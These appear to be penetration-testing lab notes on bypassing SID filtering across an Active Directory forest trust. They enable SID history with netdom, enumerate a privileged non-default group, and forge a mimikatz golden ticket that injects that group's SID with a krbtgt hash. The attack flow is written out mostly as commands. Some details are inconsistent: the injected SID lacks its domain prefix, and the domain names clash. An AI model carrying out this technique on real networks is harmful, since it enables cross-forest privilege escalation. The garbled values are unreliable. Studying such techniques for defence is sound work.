# Extra SIDs

We could re-utilise the Extra SIDs technique, but it will be blocked by SID filtering

## SID Filtering

* The ExtraSids field are filtered, so group membership are not blindly trusted
* Even we use SID history to disable SID filtering - for migration period
  * The same technique will be blocked
    * Microsoft dictated that any SID with a RID less than 1000 will always be filtered regardless of the SID history setting
  * Use non-default group

```powershell
# To use netdom to enable SID history
# On DC on XDRLAB2.LOCAL
C:\> netdom trust xdrlab2.local /d:xdrlab1.local /enablesidhistory:yes

# Check result
PS C:\> Get-DomainTrust -Domain xdrlab2.local
...
TrustAttributes : TREAT_AS_EXTERNAL,FOREST_TRANSITIVE

# Below would be the actual attack flow
PS C:\> Get-DomainGroupMember -Identity "Administrators" -Domain xdrlab2.local
...
MemberDistinguishedName : CN=powerGroup,OU=corp2Groups,DC=corp2,DC=com
MemberSID : S-1-5-21-4182647938-3943167060-1815963754-1106

# So the powerGroup would be the good target
mimikatz # kerberos::golden /user:fakeuser /domain:xdrlab1.local /sid:S-1-5-21-1095350385-1831131555-2412080359 /krbtgt:22722f2e5074c2f03938f6ba2de5ae5c /sids:4182647938-3943167060-1815963754-1106 /ptt
```
